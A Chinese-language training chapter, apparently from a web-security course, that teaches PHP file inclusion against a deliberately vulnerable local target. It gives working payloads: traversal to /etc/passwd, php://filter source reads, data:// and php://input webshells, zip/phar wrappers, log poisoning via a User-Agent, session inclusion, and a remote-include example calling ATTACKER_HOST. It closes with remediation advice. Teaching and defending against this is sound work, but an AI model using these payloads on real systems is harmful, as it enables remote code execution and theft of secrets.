文件包含
========================================

本节导学
----------------------------------------
- 学完能做到：判断一个 ``file=`` 参数是“包含可控”还是“白名单映射”，用六种手法各打通一次：穿越读文件、filter 读源码、data 执行、zip/phar 封包、日志包含、session 包含。
- 前置知识：PHP 的文件包含语义（见 basic/web）、Linux 常见日志与临时目录位置（见 basic/os）。
- 真实工作中的位置：包含点单独看常是“任意文件读取”，一旦能控内容就是 RCE。挖到包含先问一句：我能不能让某个文件里出现我的代码。

原理
----------------------------------------
``include`` 的语义是“把目标文件的内容当成 PHP 代码接着执行”，而不是“把内容读出来展示”。所以包含点的风险有两层：读到了不该读的文件，以及执行了不该执行的内容。后缀不参与判断——包含一个 ``.jpg`` 也会按 PHP 解析里面的 ``<?php``。

类比：你让助理“照着附件清单去档案室取文件，取到就直接照上面写的办”。清单里若写着别人的内部通知，他照样执行；而你只需要让清单指向一个自己能投递文件的柜子。

因果链：
1. 参数被拼进包含路径：``include("inc/" . $_GET['file']);``。
2. 路径里没有白名单，也没有过滤 ``../`` 与协议前缀。
3. 攻击者可以指向系统文件（读）、指向远程地址或伪协议（执行）。
4. 若还能控制某个被包含文件的内容（日志、session、上传的图片），本地包含直接升级为命令执行。

四个 sink 的差别要记清：``include`` 出错只警告、继续执行；``require`` 出错直接终止；带 ``_once`` 的只包含一次。这决定了你构造 payload 时是“能带多个文件”还是“只能中一次”。

分类与判断
----------------------------------------
按目标位置分：
- 本地包含（LFI）：只能指本机文件。判据是 ``?file=/etc/passwd`` 有内容。
- 远程包含（RFI）：能指外部 URL 并执行。判据是 ``?file=http://ATTACKER_HOST/shell.txt`` 回显结果。
- 伪协议：``php://``、``data://``、``zip://``、``phar://``，判据是直接用协议前缀仍被接受。

按回显分：内容回显型（能读到文件）、报错型（只泄露路径）、盲型（只能靠副作用，例如写日志）。

按可控性分：能控路径但不能控内容时，思路是“找已存在且含我输入的文件”；能控内容时（上传、日志、session），思路是“造一个可执行的包含目标”。

前置知识速查
----------------------------------------
1. 关键配置：``allow_url_include=On`` 才允许 http/ftp/php://input、data:// 这类远程包含；``allow_url_fopen=On`` 影响 ``php://filter`` 之外的远程读取；``open_basedir`` 会把可访问目录限制住。
2. 伪协议格式：``php://filter/convert.base64-encode/resource=index.php``、``data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+``、``zip://uploads/a.zip%23shell.php``、``phar://uploads/a.phar/shell.php``。
3. 路径穿越：``../../../../etc/passwd``，深度不够就多加几层；Windows 用 ``..\..\windows\win.ini``。
4. 日志位置：Apache 是 ``/var/log/apache2/access.log``，Nginx 是 ``/var/log/nginx/access.log``，SSH 是 ``/var/log/auth.log``，XAMPP 在 ``apache/logs/access.log``。
5. session 位置：``/var/lib/php/sessions/sess_SESSIONID``，也可用 ``session_save_path()`` 的返回值确认。

环境准备
----------------------------------------
起一个最小靶子，存成 ``include.php``：

::

    <?php
    $f = $_GET['file'];
    include("pages/" . $f);
    ?>

启动并准备“可投递内容”的两处位置：

::

    php -S 0.0.0.0:PORT -t .
    # 造一个上传目录，充当可写位置
    mkdir -p pages uploads && echo 'hello' > pages/a.txt

判据：``?file=a.txt`` 输出 hello，``?file=../../../../etc/passwd`` 输出 passwd 内容，说明穿越没被拦。

分步实操
----------------------------------------
Step 1：确认包含与穿越
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先分清是“读”还是“执行”，再把路径穿出去。

::

    ?file=a.txt
    ?file=../../../../etc/passwd
    ?file=../../../../etc/hostname
    ?file=php://filter/convert.base64-encode/resource=../../../../etc/passwd

应看到：前两个直接输出内容；第三个确认可读；第四个输出一段 base64（说明伪协议可用）。
判读：报错里会带出“被拼接后的绝对路径”，这行信息等于告诉你相对层数。文件读不到但目录存在时，报错与空白的差别就是判据。

Step 2：用 filter 读源码
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：直接包含 php 文件会被执行、看不到源码；用 base64 编码绕过。

::

    ?file=php://filter/convert.base64-encode/resource=include.php
    ?file=php://filter/read=convert.base64-encode/resource=../config.php

应看到：一整段 base64，本地解码后是源码。
判读：这一步既能读配置里的数据库口令，也能看清过滤逻辑。若返回空，可能是 ``open_basedir`` 限制或路径写错。

Step 3：直接执行代码
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：能控内容时，让被包含的文件里出现 PHP 代码。

::

    # data 伪协议：要求 allow_url_include=On
    ?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+
    ?file=data://text/plain,<?php system($_GET['c']);?>

    # php://input：代码放在 POST 体里
    POST /include.php?file=php://input
    <?php system('id'); ?>

应看到：命令输出（``uid=...``）。
判读：``data://`` 与 ``php://input`` 都受 ``allow_url_include`` 限制，PHP 5.2 之后默认关闭。都失败说明只能走“本地已有文件”的路子。

Step 4：打包绕过内容限制
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：上传 zip 或 phar，再用伪协议指向包内文件。

::

    # 上传 uploads/a.zip（内含 shell.php），再包含
    ?file=zip://uploads/a.zip%23shell.php
    ?file=phar://uploads/a.phar/shell.php

应看到：包内脚本被执行。
判读：``zip://`` 要求路径中的 ``#`` 编码成 ``%23``；``phar://`` 在 PHP 8 之后对反序列化元数据更严格，但仍能当文件系统用。两个都依赖“能先上传一个包”。

Step 5：日志包含
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把 PHP 代码写进访问日志，再包含日志文件。

::

    # 1. 让 UA 里带代码，这一条请求会进 access.log
    curl -A "<?php system(\$_GET['c']);?>" http://TARGET/

    # 2. 包含日志，带上参数执行
    ?file=../../../../var/log/apache2/access.log&c=id

应看到：日志内容被当成 PHP 执行，页面里出现 uid。
判读：日志里的 ``<?php`` 可能被 Apache 转义成 ``\x3c?php``，这时改用“不含尖括号的等价写法”或换 nginx 日志；也可以包含 ``/proc/self/environ`` 配合 UA 注入。

Step 6：session 包含
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先让 session 文件里出现代码，再包含它。

::

    # 1. 找一处会把用户输入写进 session 的功能（昵称、备注、搜索词）
    # 2. 提交 <?php system($_GET['c']);?>
    # 3. 包含 session 文件
    ?file=../../../../var/lib/php/sessions/sess_SESSIONID

应看到：执行成功；session 文件名就是 ``sess_`` 加 Cookie 里的 PHPSESSID。
判读：session 内容会被序列化包裹（``key|s:len:"..."``），代码要放在值里且长度字段对得上；写不进去就换别的可写点。

Step 7：截断的历史条件
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：后缀被强行拼接（``include($f . ".php")``）时，让拼接失效。

::

    ?file=../../../../etc/passwd%00
    ?file=../../../../etc/passwd/./././././././././././././././.

应看到：前者在旧环境读到 passwd，后者靠把路径撑过长度上限让后缀被丢掉。
判读：``%00`` 截断要求 ``magic_quotes_gpc=Off`` 且 PHP 小于 5.3.4；长度截断要求 PHP 小于 5.2.8。新版本上这两招都失效，别再当通解用。

验证与判读
----------------------------------------
成功的证据链：能指到一个我指定的文件（读）→ 或能执行我写入的内容（执行）→ 或能通过日志/session 在无上传点时造出内容。
失败时先查三件事：``allow_url_include`` 是否为 On、``open_basedir`` 是否限制了目录、被拼的路径前后缀是否把我的路径破坏了（看报错里的完整路径）。

常见坑
----------------------------------------
- 包含 php 文件却看到空白：它被执行了，输出被吞掉，改用 ``php://filter`` 读源码。
- ``zip://`` 一直失败：``#`` 没编码成 ``%23``，或者包的绝对路径写错。
- 日志包含读到的是一堆 HTML：日志被转义，换日志类型或改注入点。
- session 包含找不到文件：session 保存路径被改到 Redis 或别的目录，先用 ``phpinfo`` 确认。
- 远程包含返回源码而不是执行：目标只拿到了内容没经过 PHP 解析，说明是“读”不是“包含”。

练习
----------------------------------------
1. 用 ``php://filter`` 读出靶子的 ``include.php`` 源码，指出它的拼接方式。
2. 把靶子改成 ``include($f . ".php")``，在不改 PHP 版本的前提下，想办法读到 ``/etc/passwd``。
3. 用 UA 注入把 ``id`` 的结果写进日志并包含执行，写出完整的两条请求。
4. 造一个 phar 包并包含其中脚本，说明与 zip 方式的前提差异。
5. 给靶子加白名单（只允许 ``a.txt``、``b.txt``），再说明为什么这类实现仍然可能被绕过（提示：可控符号链接与路径等价写法）。

小结
----------------------------------------
原理是“包含即执行”，判据是“路径可控 + 内容可控”，动作是“穿越读 → filter 读源码 → 造内容 → 包含执行”。
修复主线：参数映射成固定文件名、``open_basedir`` 限定目录、关掉 ``allow_url_include``、上传目录与包含目录分离。

参考链接
----------------------------------------
- `PortSwigger File path traversal <https://portswigger.net/web-security/file-path-traversal>`_
- `PHP 手册：支持的协议与封装协议 <https://www.php.net/manual/zh/wrappers.php>`_
- `PayloadsAllTheThings File Inclusion <https://github.com/swisskyrepo/PayloadsAllTheThings>`_
- `LFI Cheat Sheet <https://highon.coffee/blog/lfi-cheat-sheet/>`_
